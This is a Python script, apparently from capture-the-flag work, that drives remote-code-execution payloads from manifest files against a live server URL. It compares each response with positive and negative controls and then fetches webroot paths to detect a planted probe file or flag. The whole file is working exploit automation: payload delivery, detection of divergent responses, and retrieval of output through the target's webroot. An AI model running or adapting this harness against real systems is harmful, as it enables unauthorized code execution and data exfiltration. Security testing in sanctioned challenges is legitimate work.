#!/usr/bin/env python3
"""Live manifest probe with follow-up webroot exfil fetches for RCE gadgets."""
from __future__ import annotations

import argparse
import importlib.util
import json
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
KNOWN_RCE_MARKERS = ["CDX04_RCE_NONCE_20260705", "CDX04_GADGET_NONCE_20260705", "NHNC{"]
WEBROOT_PATHS = [
    "/codex04_rce_probe.txt",
    "/./codex04_rce_probe.txt",
    "/static/codex04_rce_probe.txt",
]


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def latest_manifest() -> Path:
    roots = [
        HERE / "selected-rce-variant-payloads",
        HERE / "digest-truncation-payloads",
        HERE / "selected-b64-payloads",
    ]
    paths = []
    for root in roots:
        paths.extend(root.glob("*/manifest.json"))
    if not paths:
        raise SystemExit("no manifest found")
    return sorted(paths)[-1]


def has_marker(text: str, markers: list[str]) -> bool:
    return any(marker in text for marker in markers)


def is_divergent_load_class(row: dict, generic_bad_classes: set[str]) -> bool:
    cls = str(row.get("class", ""))
    if cls in {"state-model", "FORGED_STATE_TEXT", "RCE_OR_FLAG_TEXT"}:
        return True
    if cls.startswith("message:") or cls.startswith("json:"):
        return True
    if cls.startswith("error:") and cls not in generic_bad_classes:
        return True
    parsed = row.get("response", {}).get("json")
    return isinstance(parsed, dict) and any(key in parsed for key in ("cucumbers", "state", "message"))


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base", required=True)
    parser.add_argument("--manifest", default="")
    parser.add_argument("--limit", type=int, default=120)
    parser.add_argument("--timeout", type=float, default=12.0)
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--marker", action="append", default=[], help="extra marker/nonce to stop on")
    parser.add_argument(
        "--continue-after-divergence",
        action="store_true",
        help="record markerless load differentials but keep probing; useful for local model validation",
    )
    args = parser.parse_args()
    markers = KNOWN_RCE_MARKERS + args.marker

    manifest_path = Path(args.manifest) if args.manifest else latest_manifest()
    if not manifest_path.is_absolute():
        manifest_path = HERE / manifest_path
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    selected = manifest["selected"][: args.limit]
    selected = [rec for rec in selected if "rce" in str(rec.get("loader_target", "")).lower() or "rce" in str(rec.get("rce_variant", "")).lower()]

    if args.dry_run:
        print(
            json.dumps(
                {
                    "manifest": str(manifest_path),
                    "rce_payload_count": len(selected),
                    "webroot_paths": WEBROOT_PATHS,
                    "markers": markers,
                    "first": selected[:5],
                },
                indent=2,
            )
        )
        return 0

    oracle = load_oracle()
    run_dir = HERE / "live-rce-exfil-output" / time.strftime("%Y%m%d-%H%M%S")
    run_dir.mkdir(parents=True, exist_ok=True)
    client = oracle.Client(args.base, run_dir, args.timeout)
    rows = []
    rows.append({"label": "state", "family": "session", "response": client.state(), "class": "session"})
    rows.append(
        oracle.run_probe(
            client,
            oracle.Probe(
                label="positive_sample_5_before_rce_exfil_manifest",
                family="positive-control",
                body=oracle.sample_body(oracle.SAMPLES[5]),
                payload_path="README sample 5",
            ),
            markers,
        )
    )
    bad_digest_row = oracle.run_probe(
        client,
        oracle.Probe(
            label="generic_bad_digest_before_rce_exfil_manifest",
            family="negative-control",
            body=oracle.save_body(oracle.SAMPLES[5]["b64"], "0" * 64),
            payload_path="README sample 5 b64 + all-zero digest",
            note="baseline class for generic bad digest",
        ),
        markers,
    )
    rows.append(bad_digest_row)
    generic_bad_classes = {str(bad_digest_row.get("class", ""))}

    found = []
    divergences = []
    for idx, rec in enumerate(selected):
        body = (HERE / rec["selected_file"]).read_bytes()
        probe = oracle.Probe(
            label=f"rce_exfil_{idx:03d}_{rec.get('rce_variant', rec.get('loader_target'))}_{rec.get('label')}",
            family="rce-exfil-manifest",
            body=body,
            payload_path=rec["selected_file"],
            note=json.dumps(rec, sort_keys=True),
        )
        row = oracle.run_probe(client, probe, markers)
        rows.append(row)
        body_text = row.get("response", {}).get("body_preview", "")
        if has_marker(body_text, markers):
            found.append({"kind": "load-response", "row": row})
            break
        if is_divergent_load_class(row, generic_bad_classes):
            divergence = {"kind": "load-divergence", "generic_bad_classes": sorted(generic_bad_classes), "row": row}
            if args.continue_after_divergence:
                divergences.append(divergence)
            else:
                found.append(divergence)
                break

        for path in WEBROOT_PATHS:
            rec_get, get_body = client.request("GET", path, headers={"Accept": "text/plain,*/*"}, tag=f"fetch-webroot-{idx:03d}")
            get_text = get_body.decode("utf-8", "replace")
            get_row = {"label": f"fetch_after_{idx:03d}", "path": path, "response": rec_get, "body_preview": get_text[:1000]}
            rows.append(get_row)
            if has_marker(get_text, markers):
                found.append({"kind": "webroot-fetch", "path": path, "row": get_row})
                break
        if found:
            break

    oracle.write_jsonl(run_dir / "results.jsonl", rows)
    summary = {
        "base": args.base,
        "manifest": str(manifest_path),
        "row_count": len(rows),
        "found": found,
        "divergences": divergences,
    }
    (run_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if found else 1


if __name__ == "__main__":
    raise SystemExit(main())
